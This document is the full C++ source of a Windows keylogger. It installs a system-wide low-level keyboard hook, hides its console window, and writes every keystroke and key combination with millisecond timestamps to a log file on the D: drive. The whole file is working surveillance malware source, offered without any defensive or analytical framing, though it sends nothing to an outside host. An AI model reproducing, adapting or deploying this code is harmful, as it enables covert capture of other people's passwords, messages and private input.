#include <windows.h>
#include <fstream>
#include <string>
#include <chrono>
#include <iomanip>
#include <sstream>
#include <vector>
#include <unordered_set>

std::ofstream logFile;
HHOOK keyboardHook;
std::unordered_set<int> pressedKeys;
std::vector<int> keySequence;
std::string ws2s(const std::wstring& wide_str) {
    if (wide_str.empty()) return std::string();
    int size_needed = WideCharToMultiByte(CP_UTF8, 0, wide_str.c_str(), (int)wide_str.length(), nullptr, 0, nullptr, nullptr);
    if (size_needed <= 0) {
        return "";
    }
    std::string narrow_str(size_needed, 0);
    WideCharToMultiByte(CP_UTF8, 0, wide_str.c_str(), (int)wide_str.length(), &narrow_str[0], size_needed, nullptr, nullptr);
    return narrow_str;
}

std::string GetCurrentDatetime() {
    auto now = std::chrono::system_clock::now();
    auto now_time = std::chrono::system_clock::to_time_t(now);
    auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(now.time_since_epoch()) % 1000;

    std::tm bt;
    localtime_s(&bt,&now_time);

    std::ostringstream oss;
    oss << "[" << std::put_time(&bt, "%Y-%m-%d %H:%M:%S") << "." << std::setfill('0') << std::setw(3) << ms.count() << "]";
    return oss.str();
}

std::string GetKeyName(int vkCode) {
    char keyName[256];
    switch (vkCode) {
        case VK_ESCAPE: return "ESC";
        case VK_SHIFT: return "SHIFT";
        case VK_CONTROL: return "CTRL";
        case VK_MENU: return "ALT";
        case VK_RETURN: return "ENTER";
        case VK_SPACE: return "SPACE";
        case VK_BACK: return "BACKSPACE";
        case VK_TAB: return "TAB";
        case VK_CAPITAL: return "CAPSLOCK";
        case VK_LWIN: return "LWIN";
        case VK_RWIN: return "RWIN";
        case VK_APPS: return "APPS";
        case VK_INSERT: return "INSERT";
        case VK_DELETE: return "DELETE";
        case VK_HOME: return "HOME";
        case VK_END: return "END";
        case VK_PRIOR: return "PAGEUP";
        case VK_NEXT: return "PAGEDOWN";
        case VK_SNAPSHOT: return "PRINTSCREEN";
        case VK_SCROLL: return "SCOLLLOCK";
        case VK_PAUSE: return "PAUSE";
        case VK_NUMLOCK: return "NUMLOCK";
        case VK_LEFT: return "LEFT";
        case VK_RIGHT: return "RIGHT";
        case VK_UP: return "UP";
        case VK_DOWN: return "DOWN";
        case VK_F1 ... VK_F24: return "F" + std::to_string(vkCode - VK_F1 + 1);
        case VK_NUMPAD0 ... VK_NUMPAD9: return "NUMPAD" + std::to_string(vkCode - VK_NUMPAD0);
        case VK_MULTIPLY: return "NUMPAD*";
        case VK_ADD: return "NUMPAD+";
        case VK_SUBTRACT: return "NUMPAD-";
        case VK_DECIMAL: return "NUMPAD.";
        case VK_DIVIDE: return "NUMPAD/";
    }

    BYTE keyboardState[256] = {0};
    GetKeyboardState(keyboardState);
    WCHAR unicodeChars[5] = {0};

    if (ToUnicode(vkCode, 0, keyboardState, unicodeChars, 4, 0) > 0) {
        std::wstring wstr(unicodeChars);
        return ws2s(wstr);
    }

    if (GetKeyNameTextA(MapVirtualKeyA(vkCode, 0) << 16, keyName, 256) == 0) {
        logFile << GetCurrentDatetime() << " [ERROR] Failed to get key name for vkCode: " << vkCode << std::endl;
        return "UNKNOWN";
    }
    return keyName;
}

void LogKeyCombination() {
    if (pressedKeys.empty()) return;

    std::string combination;
    for (int key : keySequence) {
        if (!combination.empty()) combination += "+";
        combination += GetKeyName(key);
    }

    logFile << GetCurrentDatetime() << " " << combination << std::endl;
    keySequence.clear();
}

LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode >= 0) {
        KBDLLHOOKSTRUCT* pKey = (KBDLLHOOKSTRUCT*)lParam;

        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
            if (pressedKeys.find(pKey->vkCode) == pressedKeys.end()) {
                pressedKeys.insert(pKey->vkCode);
                keySequence.push_back(pKey->vkCode);
                LogKeyCombination();
            }
        }
        else if (wParam == WM_KEYUP || wParam == WM_SYSKEYUP) {
            pressedKeys.erase(pKey->vkCode);
        }
    }
    return CallNextHookEx(keyboardHook, nCode, wParam, lParam);
}

void SetCode() {
    keyboardHook = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardProc, NULL, 0);
    if (!keyboardHook) {
        logFile << GetCurrentDatetime() << " [ERROR] Failed to set keyboard hook." << std::endl;
    }
}

void ReleaseCode() {
    if (!UnhookWindowsHookEx(keyboardHook)) {
        logFile << GetCurrentDatetime() << " [ERROR] Failed to release keyboard hook." << std::endl;
    }
}

int main() {
    FreeConsole();
    logFile.open("D:\\keylog.log", std::ios::out | std::ios::app);
    if (!logFile.is_open()) {
        return -1;
    }

    logFile << GetCurrentDatetime() << " [INFO] Keylogger started." << std::endl;

    SetCode();

    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        if (msg.message == WM_CLOSE || msg.message == WM_DESTROY || (msg.message == WM_ENDSESSION && msg.wParam == TRUE)) break;       
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }

    ReleaseCode();
    logFile << GetCurrentDatetime() << " [INFO] Keylogger stopped." << std::endl;
    logFile.close();
    return 0;
}